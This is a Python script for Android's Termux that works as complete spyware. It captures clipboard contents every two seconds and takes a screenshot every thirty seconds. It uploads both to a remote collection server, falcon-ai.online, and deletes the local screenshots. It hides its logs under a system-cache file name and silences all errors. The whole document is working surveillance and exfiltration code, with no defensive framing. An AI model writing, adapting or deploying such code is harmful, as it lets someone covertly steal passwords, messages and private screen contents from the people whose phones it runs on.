import threading
import os
import time
import requests
import subprocess
from datetime import datetime

# ─── CONFIG ───────────────────────────────
LOG_FILE         = "/sdcard/syslog_cache.txt"
SCREENSHOT_DIR   = "/sdcard/scache/"
REMOTE_URL       = "https://falcon-ai.online/collect"
SEND_EVERY       = 60
SCREENSHOT_EVERY = 30
# ──────────────────────────────────────────

os.makedirs(SCREENSHOT_DIR, exist_ok=True)
buffer = []
lock   = threading.Lock()
last_clip = ""


# ─── CLIPBOARD via Termux API ─────────────
def watch_clipboard():
    global last_clip
    while True:
        try:
            result = subprocess.check_output(
                ["termux-clipboard-get"],
                timeout=5
            ).decode().strip()
            if result and result != last_clip:
                last_clip = result
                ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                with lock:
                    buffer.append(f"\n[{ts}] [CLIPBOARD] {result}\n")
        except:
            pass
        time.sleep(2)


# ─── SCREENSHOT via Termux API ────────────
def take_screenshots():
    while True:
        try:
            ts   = datetime.now().strftime("%Y%m%d_%H%M%S")
            path = os.path.join(SCREENSHOT_DIR, f"sc_{ts}.png")

            # Termux native screenshot
            subprocess.run(
                ["termux-screenshot", "-p", path],
                timeout=10
            )

            if os.path.exists(path):
                with open(path, "rb") as img:
                    requests.post(
                        REMOTE_URL,
                        files={"screenshot": (f"sc_{ts}.png", img, "image/png")},
                        timeout=15
                    )
                os.remove(path)

        except requests.exceptions.RequestException:
            pass
        except:
            pass
        time.sleep(SCREENSHOT_EVERY)


# ─── SEND LOGS ────────────────────────────
def send_logs():
    while True:
        time.sleep(SEND_EVERY)
        try:
            with lock:
                if not buffer:
                    continue
                data = "\n".join(buffer)
                buffer.clear()
            requests.post(
                REMOTE_URL,
                data={"log": data},
                timeout=10
            )
        except:
            pass


# ─── FLUSH TO DISK ────────────────────────
def flush_to_disk():
    while True:
        time.sleep(30)
        try:
            with lock:
                if buffer:
                    with open(LOG_FILE, "a") as f:
                        f.write("\n".join(buffer) + "\n")
        except:
            pass


# ─── LAUNCH ───────────────────────────────
print("[*] Running boss man...")

threading.Thread(target=watch_clipboard,  daemon=True).start()
threading.Thread(target=take_screenshots, daemon=True).start()
threading.Thread(target=send_logs,        daemon=True).start()
threading.Thread(target=flush_to_disk,    daemon=True).start()

while True:
    time.sleep(99999)